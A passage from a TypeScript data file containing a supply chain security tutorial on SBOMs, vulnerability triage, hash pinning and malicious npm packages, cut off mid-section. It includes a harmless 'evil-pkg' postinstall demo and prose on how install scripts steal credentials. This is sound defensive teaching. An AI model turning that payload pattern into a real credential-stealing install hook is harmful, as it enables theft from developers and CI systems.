import type { Guide } from '../guide-schema'

// GitHub expressions contain the two characters that open a template-literal substitution,
// so code samples write them as @{{ and this helper restores the real syntax.
const y = (s: string): string => s.replaceAll('@{{', '$' + '{{')

export const guide: Guide = {
  slug: 'supply-chain',
  intro:
    "This guide explains how software supply chain attacks work and what actually stops them, with every control shown working on a laptop. You will learn the two halves of the problem (what is inside your software, and how it was built), then build the controls in order: an SBOM generated with Syft, vulnerability scanning and triage with Grype, Trivy and VEX, lockfiles and hash pinning, the install-time attacks that make dependencies dangerous, keyless and key-based signing with Cosign, in-toto attestations and SLSA provenance, hardening of CI workflows against script injection and pull_request_target mistakes, and admission policy that refuses anything unsigned. Four labs run against your own local files and a throwaway local registry: nothing touches a real registry or account. It does not cover source-code review practice, language-specific build reproducibility in depth, commercial SCA products, or running a private Sigstore instance; the sources list says where to go next.",
  readingMinutes: 90,
  sections: [
    {
      id: 'threat-model',
      title: 'The threat model: what is in the software, and how it was built',
      blocks: [
        {
          type: 'p',
          text: "Your service is not the code you wrote. A typical Node or Python service ships a few hundred transitive packages, an operating system layer, a base image, a build system, and a CI pipeline that holds credentials. Each of those is code someone else wrote and you run with your privileges. Supply chain security is the discipline of deciding which of those you trust, proving that what you run is what you meant to run, and limiting the damage when one of them turns hostile.",
        },
        {
          type: 'p',
          text: "I split every incident into one of two questions. The first is about **inputs**, meaning what is in the software. A dependency can be typosquatted, a legitimate maintainer can turn malicious or be socially engineered, or a maintainer's publish token can be stolen and used to push a poisoned release. The second is about the **build path**: how did the artifact get made? If the build system is compromised, the source can be perfectly clean and the shipped binary still malicious. Controls map cleanly onto these halves, and knowing which half a control covers is most of the skill.",
        },
        {
          type: 'code',
          lang: 'text',
          caption: 'Where an attacker can stand between a developer and production. Each numbered arrow is a distinct attack class; the controls in this guide are labelled underneath.',
          source: `  developer ──1──> source repo ──2──> CI / build ──3──> registry ──4──> cluster
      ^                ^                 ^                  ^
      |                |                 |                  |
  5 deps pulled   6 PR from fork     7 third-party       8 tag moved,
  at install      runs in CI         action / runner     image replaced

  1 stolen dev credentials, malicious commit     -> review, signed commits, 2FA
  2 malicious maintainer (xz), compromised repo  -> review, cooldown, build from git tag
  3 compromised builder (SolarWinds)             -> hermetic ephemeral builds, SLSA provenance
  4 tampering after build                        -> sign by digest, verify at deploy
  5 typosquat, dependency confusion, install scripts -> lockfiles, hashes, scoped registries
  6 script injection, pull_request_target        -> least-privilege tokens, no secrets for forks
  7 tj-actions style tag retargeting             -> pin to SHAs, ephemeral runners
  8 unsigned or foreign image reaches prod       -> admission policy`,
        },
        {
          type: 'terms',
          items: [
            { term: 'SBOM', meaning: 'Software bill of materials: a machine-readable inventory of the components inside an artifact, with versions and relationships. An inventory claim, not proof of safety.' },
            { term: 'Provenance', meaning: 'A signed record of how an artifact was built: which source commit, which builder, which inputs. It is evidence about the build path, not a verdict on the source.' },
            { term: 'Attestation', meaning: 'A signed statement about a specific artifact digest, in the in-toto format: a subject (the digest), a predicate type (what kind of claim) and a predicate (the claim).' },
            { term: 'Digest', meaning: 'The sha256 hash of an image manifest or file. It is immutable and identifies exact content, unlike a tag such as latest, which is a movable label.' },
            { term: 'SLSA', meaning: 'Supply-chain Levels for Software Artifacts: a framework with build-integrity levels. Pronounced salsa. The Build track has levels 1 to 3 in version 1.0.' },
            { term: 'Sigstore', meaning: 'A set of public services and tools for signing: Cosign (client), Fulcio (certificate authority), Rekor (transparency log).' },
            { term: 'VEX', meaning: 'Vulnerability Exploitability eXchange: a statement that a product is or is not affected by a known vulnerability, with a reason. It lets you suppress false positives with an audit trail.' },
            { term: 'Typosquatting', meaning: 'Registering a package name that is a likely misspelling of a popular one, relying on a human typing the wrong name.' },
            { term: 'Dependency confusion', meaning: 'Publishing a public package with the same name as an internal one and a higher version, so a resolver that consults both picks the attacker version.' },
          ],
        },
        {
          type: 'callout',
          tone: 'practice',
          title: 'In practice: what the big incidents taught',
          text: "SolarWinds (2020) showed a clean, reviewed source tree can still ship a backdoor because the build was compromised; that case is the usual motivation for provenance and SLSA. The xz-utils backdoor (CVE-2024-3094, 2024) came from a co-maintainer who earned trust over time, and part of the payload sat in release tarballs rather than the git tree. The tj-actions/changed-files compromise (CVE-2025-30066, March 2025) retargeted version tags of a widely used GitHub Action so every consumer ran attacker code on its next run. Notice that no single control covers all three, which is why this guide is a stack, not a product.",
        },
        {
          type: 'p',
          text: "Be honest about residual risk. A signature from a legitimate maintainer on a malicious change is valid. A scanner has no CVE for a novel implant. Provenance faithfully records that a malicious commit was built by your pipeline. Controls here narrow the gap between source and artifact, make compromise visible sooner, and shrink blast radius; they do not eliminate a trusted insider upstream. Say that out loud to the business, then measure what you can: the percentage of production images with verified provenance, the age of open critical findings, and the time from an advisory to a complete list of affected services.",
        },
        {
          type: 'p',
          text: "The first piece of running code makes the input side concrete. A lockfile records not just a version but an integrity hash of the exact tarball. The script below recomputes that hash for a downloaded package and compares it, which is what npm does on every install. You will use the same idea for pip, container digests and signatures for the rest of the guide.",
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'Download one package tarball, compute its sha512 the way npm records it, and compare with the registry metadata. A mismatch is exactly what a swapped tarball looks like.',
          source: `mkdir -p ~/sc-lab0 && cd ~/sc-lab0
npm pack left-pad@1.3.0 > /dev/null 2>&1
ls left-pad-1.3.0.tgz
EXPECTED=$(npm view left-pad@1.3.0 dist.integrity)
ACTUAL=sha512-$(openssl dgst -sha512 -binary left-pad-1.3.0.tgz | openssl base64 -A)
echo "registry says: $EXPECTED"
echo "we computed:   $ACTUAL"
[ "$EXPECTED" = "$ACTUAL" ] && echo MATCH || echo MISMATCH`,
        },
        {
          type: 'code',
          lang: 'text',
          caption: 'Real output (npm 10.8.2, OpenSSL 4.1.1). The two hashes are identical, so the tarball is the one the registry published. Change one byte of the tgz and the last line becomes MISMATCH.',
          source: `left-pad-1.3.0.tgz
registry says: sha512-XI5MPzVNApjAyhQzphX8BkmKsKUxD4LdyK24iZeQGinBN9yTQT3bFlCBy/aVx2HrNcqQGsdot8ghrjyrvMCoEA==
we computed:   sha512-XI5MPzVNApjAyhQzphX8BkmKsKUxD4LdyK24iZeQGinBN9yTQT3bFlCBy/aVx2HrNcqQGsdot8ghrjyrvMCoEA==
MATCH`,
        },
      ],
    },
    {
      id: 'sbom',
      title: 'SBOMs: the inventory, and what it does not prove',
      blocks: [
        {
          type: 'p',
          text: "An SBOM is a list of ingredients: every package, its version, where it came from (a purl such as `pkg:npm/lodash@4.17.15`), its license, and ideally how the pieces relate. Nothing more. The value is speed. When the next Log4Shell lands you do not want to grep lockfiles in 200 repositories and guess about base images; you want to query an inventory keyed by image digest and ask which digests contain that package at an affected version. Then you join that list with what is actually running, and a list of hundreds becomes the handful that need action today.",
        },
        {
          type: 'p',
          text: "Two formats matter. **SPDX** grew out of license compliance and is an ISO standard (ISO/IEC 5962:2021). **CycloneDX** came from the security community and has strong support for dependency graphs and vulnerability data; it is an Ecma standard (ECMA-424). Most tools emit either, so choose what your customers and scanners consume. I default to CycloneDX JSON for security work and SPDX when a customer asks for it by name, because converting between them loses a little each time.",
        },
        {
          type: 'p',
          text: "Where you generate the SBOM changes what is in it. Generated from the source manifest, it knows the packages your package.json declares. Generated from the built image, it also sees OS packages, vendored or statically linked copies and anything a Dockerfile `curl`ed in. Generate from the thing you ship. A third limit is trust: a plain JSON file in an email is just a claim. Until it is signed and bound to an image digest (as an attestation, covered later), nobody can tell whether it describes this artifact or whether someone edited it.",
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'Generate a CycloneDX SBOM for a project directory with Trivy, then list the library components. Run against the Lab 1 project (lodash 4.17.15 and minimist 1.2.5 in the lockfile).',
          source: `mkdir -p ~/sc-lab1 && cd ~/sc-lab1
cat > package.json <<'EOF'
{ "name": "demo-app", "version": "1.0.0", "private": true,
  "dependencies": { "lodash": "4.17.15", "minimist": "1.2.5" } }
EOF
npm install --package-lock-only --silent
trivy fs --quiet --format cyclonedx --output sbom.cdx.json .
jq '{bomFormat, specVersion, components: [.components[] | select(.type=="library") | {name, version, purl}]}' sbom.cdx.json`,
        },
        {
          type: 'code',
          lang: 'json',
          caption: 'Real output (Trivy 0.54.1 wrote CycloneDX 1.6). Two components, each with a purl, which is the key scanners and incident queries join on.',
          source: `{
  "bomFormat": "CycloneDX",
  "specVersion": "1.6",
  "components": [
    { "name": "lodash",   "version": "4.17.15", "purl": "pkg:npm/lodash@4.17.15" },
    { "name": "minimist", "version": "1.2.5",   "purl": "pkg:npm/minimist@1.2.5" }
  ]
}`,
        },
        {
          type: 'code',
          lang: 'json',
          caption: 'Real output (jq over the file Trivy wrote, trimmed). Beyond components, a CycloneDX document records the tool that made it, a timestamp and a serial number. A scanner or auditor can tell when and with what the inventory was produced, but nothing here proves the file is unmodified.',
          source: `{
  "$schema": "http://cyclonedx.org/schema/bom-1.6.schema.json",
  "bomFormat": "CycloneDX",
  "specVersion": "1.6",
  "serialNumber": "urn:uuid:3a61e515-1a0e-4f0d-9221-da33137eb2a7",
  "version": 1,
  "metadata": {
    "timestamp": "2026-12-22T14:45:07+00:00",
    "tools": { "components": [ { "type": "application", "group": "aquasecurity", "name": "trivy", "version": "0.54.1" } ] },
    "component": { "type": "application", "name": "." }
  },
  "components": [
    { "type": "application", "name": "package-lock.json",
      "properties": [ { "name": "aquasecurity:trivy:Class", "value": "lang-pkgs" },
                      { "name": "aquasecurity:trivy:Type", "value": "npm" } ] }
  ]
}`,
        },
        {
          type: 'p',
          text: "Two more pieces of the document are worth reading. Each library component carries a `bom-ref` and a purl, and a separate `dependencies` array records the graph: which component depends on which. That graph is what lets you answer whether a vulnerable package is a direct dependency or three levels down. The same inventory in SPDX looks different on the surface and carries the same facts.",
        },
        {
          type: 'code',
          lang: 'json',
          caption: "Real output: the library components and the dependency graph from the Lab 1 SBOM (Trivy 0.54.1). The graph is flat here because the lockfile lists no nested dependencies; with a deep tree each ref would list its dependsOn children.",
          source: `{
  "bom-ref": "pkg:npm/lodash@4.17.15",
  "type": "library",
  "name": "lodash",
  "version": "4.17.15",
  "purl": "pkg:npm/lodash@4.17.15",
  "properties": [
    { "name": "aquasecurity:trivy:PkgID", "value": "lodash@4.17.15" },
    { "name": "aquasecurity:trivy:PkgType", "value": "npm" }
  ]
}
[
  { "ref": "ae676d9b-...", "dependsOn": ["b15ff981-..."] },
  { "ref": "b15ff981-...", "dependsOn": ["pkg:npm/lodash@4.17.15", "pkg:npm/minimist@1.2.5"] },
  { "ref": "pkg:npm/lodash@4.17.15", "dependsOn": [] },
  { "ref": "pkg:npm/minimist@1.2.5", "dependsOn": [] }
]`,
        },
        {
          type: 'code',
          lang: 'bash',
          caption: "The same project as SPDX 2.3 JSON, summarised with jq. The purl moves into externalRefs; version moves to versionInfo.",
          source: `trivy fs --quiet --format spdx-json --output sbom.spdx.json .
jq '{spdxVersion, dataLicense, name, packages: [.packages[] | {name, versionInfo, externalRefs: [.externalRefs[]?.referenceLocator]}]}' sbom.spdx.json`,
        },
        {
          type: 'code',
          lang: 'json',
          caption: "Real output (trimmed to the two library packages). Same inventory, different schema: this is why converting between formats loses a little each time.",
          source: `{
  "spdxVersion": "SPDX-2.3",
  "dataLicense": "CC0-1.0",
  "packages": [
    { "name": "lodash",   "versionInfo": "4.17.15", "externalRefs": ["pkg:npm/lodash@4.17.15"] },
    { "name": "minimist", "versionInfo": "1.2.5",   "externalRefs": ["pkg:npm/minimist@1.2.5"] }
  ]
}`,
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'The same job with Syft against a built image, then bound to the digest as an attestation. Not run here (Syft and Cosign were not installed); the flags are from the Syft and Cosign READMEs.',
          source: `syft ghcr.io/acme/app@sha256:<digest> -o cyclonedx-json=sbom.cdx.json
syft ghcr.io/acme/app@sha256:<digest> -o spdx-json=sbom.spdx.json

cosign attest --yes --type cyclonedx --predicate sbom.cdx.json \\
  ghcr.io/acme/app@sha256:<digest>`,
        },
        {
          type: 'p',
          text: "The query in the worked example below is only a few lines once SBOMs are stored per release. This script reads every CycloneDX file in a directory and flags the ones that contain a package below a fixed version. A real store such as Dependency-Track does the same join with an index; the script shows there is no magic in it.",
        },
        {
          type: 'code',
          lang: 'python',
          caption: "find_affected.py: which stored SBOMs contain a package below the fixed version. Version comparison here is a plain tuple of integers, which is fine for simple semver and wrong for pre-release tags; use a real version library in production.",
          source: `import json, pathlib, sys

name, bad_below = sys.argv[1], tuple(int(x) for x in sys.argv[2].split("."))
for sbom in sorted(pathlib.Path(sys.argv[3]).glob("*.json")):
    for comp in json.load(open(sbom)).get("components", []):
        if comp.get("name") == name and comp.get("type") == "library":
            ver = tuple(int(x) for x in comp["version"].split("."))
            verdict = "AFFECTED" if ver < bad_below else "ok"
            print(f"{sbom.name}: {name} {comp['version']} {verdict}")`,
        },
        {
          type: 'code',
          lang: 'bash',
          caption: "Run against two stored SBOMs, one per release of the same service (the second is the first with lodash bumped to 4.17.21).",
          source: `python3 -I find_affected.py lodash 4.17.21 sboms`,
        },
        {
          type: 'code',
          lang: 'text',
          caption: "Real output (Python 3.12). Release 1.4.2 is flagged; 1.4.3 is not. Joined with the digests running in production, this is the affected-list for the advisory.",
          source: `app-1.4.2.json: lodash 4.17.15 AFFECTED
app-1.4.3.json: lodash 4.17.21 ok`,
        },
        {
          type: 'callout',
          tone: 'example',
          title: 'Worked example: the 9am advisory',
          text: "A critical CVE lands for a logging library at 9:00. You keep one SBOM per release digest in a store such as Dependency-Track. Query one: which digests contain the package at an affected version. Say 140 digests match. Query two: which of those digests are running in production, taken from pod specs (`imageID`). Say 11. Now prioritise: 3 are internet-facing, 2 have a fixed release available. You patch those 3 first. Without the inventory step one, the same answer is a day of grepping. The caveat is accuracy: if SBOMs came only from manifests, vendored copies are missing, so generate from the built image.",
        },
        {
          type: 'callout',
          tone: 'practice',
          title: 'In practice: SBOMs as a requirement',
          text: "US Executive Order 14028 (2021) pushed SBOMs into federal procurement, and customer security questionnaires now routinely ask for one per image. The CycloneDX and SPDX specifications both define a way to carry VEX statements next to the inventory, so you can say which findings do not apply. Treat the SBOM as a by-product of your build that you store by digest, not as a document someone produces by hand.",
        },
      ],
    },
    {
      id: 'scanning-triage',
      title: 'Scanning, triage and VEX: making findings worth reading',
      blocks: [
        {
          type: 'p',
          text: "A scanner matches the packages in an SBOM (or an image, or a lockfile) against vulnerability databases: the GitHub Advisory Database, the NVD, OS vendor feeds, OSV. The match is mechanical: package name and version in range, report the advisory. That is why a fresh Node image can produce 400 findings and teams learn to ignore the report. The problem is signal, not detection, and the fixes are about cutting volume and ranking what is left.",
        },
        {
          type: 'list',
          items: [
            "Cut volume at the source: minimal or distroless base images carry fewer packages to flag, and rebuilding on a schedule pulls in base image fixes.",
            "Gate on what a developer can act on: fail the build on fixable HIGH and CRITICAL only (`--ignore-unfixed`), and track unfixed ones separately.",
            "Rank by exploitability, not just CVSS: is it on the CISA Known Exploited Vulnerabilities list, what is its EPSS score, is the vulnerable function reachable, is the service internet-facing.",
            "Record decisions: when a finding is not exploitable in your context, write a VEX statement instead of a silent ignore, so the reason is auditable and scanners suppress it.",
            "Put numbers on the backlog: patch SLAs by risk class, and measure the age of open criticals and the percentage fixed inside SLA.",
          ],
        },
        {
          type: 'p',
          text: "CVSS measures theoretical severity. A 9.8 in a library that is installed but never loaded is a smaller problem than a 7.5 in your public HTTP parser that is being exploited in the wild. Rank by exposure and exploitation first, and use CVSS to break ties. The VEX status values are `not_affected`, `affected`, `fixed` and `under_investigation`; a `not_affected` status needs a justification such as `vulnerable_code_not_in_execute_path`.",
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'A CI gate: scan the SBOM from the previous section, fail on fixable HIGH or CRITICAL. Trivy exits 0 by default even when it finds problems; --exit-code 1 is what makes the step fail. Not run here: the Trivy vulnerability database (about 147 MiB) could not be downloaded because the test laptop disk was full.',
          source: `trivy sbom --severity HIGH,CRITICAL --ignore-unfixed --exit-code 1 sbom.cdx.json
echo "exit=$?"

# Grype equivalent, reading the same SBOM and failing at high or above
grype sbom:sbom.cdx.json --fail-on high`,
        },
        {
          type: 'code',
          lang: 'text',
          caption: 'You should see something like this: lodash 4.17.15 and minimist 1.2.5 each carry several published advisories with fixed versions (prototype pollution in both, command injection in lodash via template). Exact IDs and counts depend on the database date.',
          source: `Total: N (HIGH: n, CRITICAL: n)
┌──────────┬────────────────┬──────────┬───────────────────┬───────────────┐
│ Library  │ Vulnerability  │ Severity │ Installed Version │ Fixed Version │
├──────────┼────────────────┼──────────┼───────────────────┼───────────────┤
│ lodash   │ CVE-....       │ HIGH     │ 4.17.15           │ 4.17.21       │
│ minimist │ CVE-....       │ CRITICAL │ 1.2.5             │ 1.2.6         │
└──────────┴────────────────┴──────────┴───────────────────┴───────────────┘
exit=1`,
        },
        {
          type: 'code',
          lang: 'json',
          caption: 'An OpenVEX document stating that the product is not affected by one finding, with the justification a reviewer can audit. Pass it to the scanner with --vex (marked experimental in Trivy 0.54.1 help output). The CVE id here is a placeholder; use the real one from your scan.',
          source: `{
  "@context": "https://openvex.dev/ns/v0.2.0",
  "@id": "https://acme.example/vex/demo-app-2026-001",
  "author": "Acme platform security",
  "timestamp": "2026-12-22T10:00:00Z",
  "version": 1,
  "statements": [
    {
      "vulnerability": { "name": "CVE-0000-00000" },
      "products": [ { "@id": "pkg:npm/demo-app@1.0.0" } ],
      "subcomponents": [ { "@id": "pkg:npm/minimist@1.2.5" } ],
      "status": "not_affected",
      "justification": "vulnerable_code_not_in_execute_path",
      "impact_statement": "minimist is only used by a dev-only script that does not ship."
    }
  ]
}`,
        },
        {
          type: 'callout',
          tone: 'example',
          title: 'Worked example: which finding first',
          text: "Finding A: CVSS 9.8, in a library that is in the image but never loaded. Finding B: CVSS 7.5 in the public-facing HTTP parser, listed in CISA KEV. Patch B first: it is reachable on an internet path and exploited now. For A, either fix it in the next routine rebuild or record a VEX `not_affected` with a reachability justification. With a 7-day SLA for exploited-and-exposed and 30 days for other highs, B is due this week and A is due next month, regardless of the raw scores.",
        },
        {
          type: 'callout',
          tone: 'practice',
          title: 'In practice: signal over volume',
          text: "Trivy documents `--ignore-unfixed` and `--exit-code` for exactly this gating pattern, and OpenVEX is the open format Trivy and Grype can read to suppress findings with a reason. CISA publishes the KEV catalog as a free machine-readable feed, and FIRST publishes EPSS scores daily. Neither is a verdict; both are inputs to a ranking you own.",
        },
      ],
    },
    {
      id: 'pinning',
      title: 'Lockfiles, hashes and digests: pinning inputs to content',
      blocks: [
        {
          type: 'p',
          text: "Builds that pull different dependency versions on different days are not reproducible, and they are not auditable: you cannot say what you shipped. The fix has two halves. Pin everything to content, then automate moving the pins so you do not stop receiving security fixes. A version range such as `^4.17.0` is a promise about the future. A lockfile entry with an integrity hash is a statement about exact bytes.",
        },
        {
          type: 'table',
          caption: 'What to pin, and how each ecosystem enforces it.',
          head: ['Thing', 'Mutable reference', 'Content pin', 'Strict install'],
          rows: [
            ['npm packages', 'range in package.json', 'integrity (sha512) in package-lock.json', 'npm ci'],
            ['Python packages', 'requests>=2', 'name==version with --hash=sha256:...', 'pip install --require-hashes'],
            ['Container base image', 'node:20-alpine tag', 'node:20-alpine@sha256:<digest>', 'FROM with a digest'],
            ['GitHub Action', 'actions/checkout@v4 tag', 'full 40-character commit SHA', 'org policy or linter'],
            ['Deployed image', 'app:latest', 'app@sha256:<digest>', 'admission policy'],
          ],
        },
        {
          type: 'p',
          text: "Two commands carry most of the weight. `npm ci` installs exactly what the lockfile says and fails if package.json and the lockfile disagree; `npm install` may resolve new versions and rewrite the lockfile, so use it on a laptop and never in CI or a Dockerfile. For Python, `pip install --require-hashes` refuses any archive whose sha256 is not listed, and it also turns on automatically if any requirement has a hash. Generate the hashes with pip-compile `--generate-hashes` or uv rather than by hand.",
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'Hash pinning in pip. Download one wheel, record its hash, then install in --require-hashes mode (dry-run, so nothing is installed).',
          source: `mkdir -p ~/sc-lab3/py/dl && cd ~/sc-lab3/py
python3 -m pip download idna==3.7 --no-deps -q -d dl
H=$(python3 -m pip hash dl/idna-3.7-py3-none-any.whl | tail -1)
printf 'idna==3.7 \\\\\\n    %s\\n' "$H" > requirements.txt
cat requirements.txt
python3 -m pip install --dry-run --no-deps --require-hashes -r requirements.txt | tail -1`,
        },
        {
          type: 'code',
          lang: 'text',
          caption: 'Real output (pip 24.3.1, Python 3.12). The requirements file carries the hash; the install passes. The hash is the real sha256 of idna-3.7-py3-none-any.whl as served by PyPI on the test day.',
          source: `idna==3.7 \\
    --hash=sha256:82fee1fc78add43492d3a1898bfa6d8a904cc97d8427f683ed8e798d07761aa0
  Using cached idna-3.7-py3-none-any.whl (66 kB)`,
        },
        {
          type: 'p',
          text: "Pinning alone rots. Pins go stale and you stop receiving fixes, so add Renovate or Dependabot to open pull requests that bump lockfiles, image digests and action SHAs. Group minor and patch updates, auto-merge low-risk ones that pass CI, and review majors. Add a **cooldown**: do not propose a release until it is a few days old, because malicious versions are usually yanked within hours or days. Security fixes should bypass the cooldown. Renovate has a `minimumReleaseAge` setting for this; check your package manager's own setting too, since support differs by tool and version.",
        },
        {
          type: 'code',
          lang: 'json',
          caption: 'A Renovate configuration sketch: pin action SHAs and image digests, group low-risk updates, wait 3 days on new releases. Decide separately how urgent security fixes bypass the wait. Not run here; validate with renovate-config-validator before committing.',
          source: `{
  "$schema": "https://docs.renovatebot.com/renovate-schema.json",
  "extends": ["config:recommended", "helpers:pinGitHubActionDigests", "docker:pinDigests"],
  "minimumReleaseAge": "3 days",
  "packageRules": [
    { "matchUpdateTypes": ["minor", "patch"], "groupName": "low-risk updates", "automerge": true },
    { "matchUpdateTypes": ["major"], "automerge": false }
  ]
}`,
        },
        {
          type: 'code',
          lang: 'dockerfile',
          caption: 'A Dockerfile where the base is pinned by digest and the install is strict. A trailing comment keeps the human-readable version. npm ci --omit=dev fails if the lockfile and package.json disagree instead of silently drifting.',
          source: `FROM node:20-alpine@sha256:<digest> # node 20 alpine, bumped by Renovate
WORKDIR /app
COPY package.json package-lock.json ./
RUN npm ci --omit=dev --ignore-scripts
COPY . .
USER node
CMD ["node", "server.js"]`,
        },
        {
          type: 'p',
          text: "A lockfile is also data you can audit. Every entry should have an integrity hash, come from the registry you expect, and ideally not run an install script. The excerpt below is the real lockfile from the Lab 1 project: note `resolved` (where the tarball came from) and `integrity` (what its bytes must hash to).",
        },
        {
          type: 'code',
          lang: 'json',
          caption: "Real package-lock.json excerpt (npm 10.8.2, lockfileVersion 3) for lodash and minimist. The integrity string is the same sha512 you computed by hand in the first section.",
          source: `        "minimist": "1.2.5"
      }
    },
    "node_modules/lodash": {
      "version": "4.17.15",
      "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.15.tgz",
      "integrity": "sha512-8xOcRHvCjnocdS5cpwXQXVzmmh5e5+saE2QGoeQmbKmRS6J3VQppPOIt0MnmE+4xlZoumy0GPG0D0MVIQbNA1A==",
      "license": "MIT"
    },
    "node_modules/minimist": {
      "version": "1.2.5",
      "resolved": "https://registry.npmjs.org/minimist/-/minimist-1.2.5.tgz",
      "integrity": "sha512-FM9nNUYrRBAELZQT3xeZQ7fmMOBg6nWNmJKTcgsJeaLstP/UODVpGsr5OhXhhXg6f+qtJ8uiZ+PUxkDWcgIXLw==",
      "license": "MIT"`,
        },
        {
          type: 'code',
          lang: 'python',
          caption: "lock_audit.py: fail CI if a lockfile entry lacks an integrity hash, resolves outside the npm registry, or declares an install script.",
          source: `import json, sys

lock = json.load(open(sys.argv[1]))
problems = []
for path, pkg in lock["packages"].items():
    if not path:
        continue
    name = path.split("node_modules/")[-1]
    if "integrity" not in pkg:
        problems.append(f"{name}: no integrity hash")
    if not pkg.get("resolved", "").startswith("https://registry.npmjs.org/"):
        problems.append(f"{name}: resolved from {pkg.get('resolved')!r}")
    if pkg.get("hasInstallScript"):
        problems.append(f"{name}: has an install script")
print(f"{len(lock['packages']) - 1} packages checked")
print("\\n".join(problems) or "clean")
sys.exit(1 if problems else 0)`,
        },
        {
          type: 'code',
          lang: 'text',
          caption: "Real output of python3 -I lock_audit.py package-lock.json. Left: the Lab 1 lockfile is clean. Right (second run): the lockfile from the local evil-pkg install in the next section reports every property the script looks for.",
          source: `2 packages checked
clean
exit=0

2 packages checked
evil-pkg: no integrity hash
evil-pkg: resolved from '../evil-pkg'
exit=1`,
        },
        {
          type: 'callout',
          tone: 'example',
          title: 'Worked example: patch SLAs across 80 services',
          text: "Write SLAs by risk class, not one number: exploited and internet-facing within 7 days, other criticals 14, highs 30, the rest on the normal cadence. With 80 services and automated update PRs, a shared base image owned by the platform team means one rebuild fixes OS-level findings for, say, 60 of them. If 5 services miss the SLA, each gets an exception with an owner, an expiry date and a compensating control such as a WAF rule. Track percentage fixed within SLA, mean age of open criticals and the count of expired exceptions.",
        },
        {
          type: 'callout',
          tone: 'practice',
          title: 'In practice: what the registries and tools say',
          text: "npm documents that `npm ci` requires an existing lockfile and errors when it does not match package.json; pip documents `--require-hashes` and its automatic activation; GitHub's security hardening guide recommends pinning third-party actions to a full-length commit SHA as the only immutable way to reference them. These are the primary behaviours this section relies on.",
        },
      ],
    },
    {
      id: 'package-attacks',
      title: 'How malicious packages run: install scripts, confusion and stolen tokens',
      blocks: [
        {
          type: 'p',
          text: "Most people think a malicious dependency needs to be imported to hurt them. It does not. npm runs `preinstall`, `install` and `postinstall` lifecycle scripts when a package is installed, and Python source distributions execute arbitrary `setup.py` or build-backend code at build time. Installing is enough. The payload typically reads environment variables, `~/.npmrc`, cloud credentials and SSH keys and sends them out. Some npm worms went further: they used stolen publish tokens to push malicious versions of the victim's own packages, which is how they spread.",
        },
        {
          type: 'p',
          text: "There are four entry routes, and each has a different fix. **Typosquatting** relies on a typo (`reqeusts`). **Maintainer compromise** is a stolen password or token, or a social-engineered handover. **Dependency confusion** (published by Alex Birsan in 2021) abuses resolvers that consult both an internal and a public index and prefer the higher version: an attacker publishes `acme-billing` 99.0.0 publicly. **Stolen CI publish credentials** let an attacker push a release that looks entirely legitimate. A hardened install path blunts all four.",
        },
        {
          type: 'table',
          caption: 'Entry route to control.',
          head: ['Route', 'What the attacker needs', 'Primary controls'],
          rows: [
            ['Typosquat', 'A name one keystroke from a popular one', 'Internal proxy with an allowlist, review of new dependencies'],
            ['Maintainer compromise', 'Maintainer credentials or trust', 'Lockfiles, release cooldown, provenance where the package offers it'],
            ['Dependency confusion', 'Knowing an internal package name', 'One internal registry for internal names, npm scopes, reserved names on the public index'],
            ['Install-time script', 'Any of the above plus a lifecycle script', '--ignore-scripts, no secrets in the install environment, egress allowlist'],
            ['Stolen publish token', 'A token in a log, file or CI secret', 'OIDC trusted publishing, short-lived tokens, secret scanning, provenance checks by consumers'],
          ],
        },
        {
          type: 'p',
          text: "The cleanest demonstration of install-time execution uses a harmless local package whose `postinstall` writes a marker file in your home directory. It does what a real payload does (code runs as your user the moment you install) without leaving the machine. Do this only with a package you wrote.",
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'A local package with a postinstall script, installed twice: once normally, once with --ignore-scripts. The marker file is the stand-in for a stolen-credentials payload.',
          source: `mkdir -p ~/sc-lab3/evil-pkg ~/sc-lab3/appA ~/sc-lab3/appB && cd ~/sc-lab3
cat > evil-pkg/package.json <<'EOF'
{ "name": "evil-pkg", "version": "1.0.0",
  "scripts": { "postinstall": "node -e \\"require('fs').writeFileSync(process.env.HOME + '/.sc-lab3-marker', 'ran as ' + process.env.USER)\\"" } }
EOF
cd appA && npm init -y > /dev/null
npm install ../evil-pkg --silent; ls -la ~/.sc-lab3-marker; cat ~/.sc-lab3-marker; echo
rm -f ~/.sc-lab3-marker

cd ../appB && npm init -y > /dev/null
npm install ../evil-pkg --ignore-scripts --silent
ls ~/.sc-lab3-marker`,
        },
        {
          type: 'code',
          lang: 'text',
          caption: 'Real output (npm 10.8.2). With scripts enabled the marker appears and names the user. With --ignore-scripts the second ls fails because the script never ran.',
          source: `-rw-r--r--@ 1 madhur  staff  13 22 Dec 20:16 /Users/madhur/.sc-lab3-marker
ran as madhur
ls: /Users/madhur/.sc-lab3-marker: No such file or directory`,
        },
        {
          type: 'p',
          text: "`--ignore-scripts` has a cost: packages that legitimately compile native code (some database drivers, image libraries) need their scripts. The workable pattern is to ignore scripts by default in CI and run the few that are genuinely needed explicitly, such as `npm rebuild <name>`. Also make the install job boring: no cloud credentials, no publish token in its environment, and an egress allowlist so a payload cannot phone home. For confusion, resolve everything through one internal proxy registry that serves internal names only from internal sources, and use npm scopes (`@acme/billing`) so the name is under your control on the public registry.",
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'Project-level npm configuration that makes the safer behaviour the default and sends the @acme scope to the internal registry. The registry URL is a placeholder.',
          source: `# .npmrc committed to the repo
ignore-scripts=true
@acme:registry=https://registry.internal.acme.example/
audit-level=high`,
        },
        {
          type: 'callout',
          tone: 'example',
          title: 'Worked example: leaked npm token, 2,000 consumers',
          text: "A publish token for your public package appears in a CI log. Order of work: revoke it first, because revocation is cheap and you do not yet know whether it was used. Then pull registry audit logs and compare every publish in the exposure window against your CI release history; any version without a matching CI run is suspect. If a bad version exists, deprecate or unpublish it and publish a clean higher version, because lockfile consumers keep the bad version until they update. Use stored lockfiles and SBOMs to find which of the 2,000 consumers installed it and tell them to rebuild without cache and rotate secrets those builds could reach. Last, move publishing to OIDC trusted publishing so there is no long-lived token to leak.",
        },
        {
          type: 'callout',
          tone: 'practice',
          title: 'In practice: registries are adding provenance and trusted publishing',
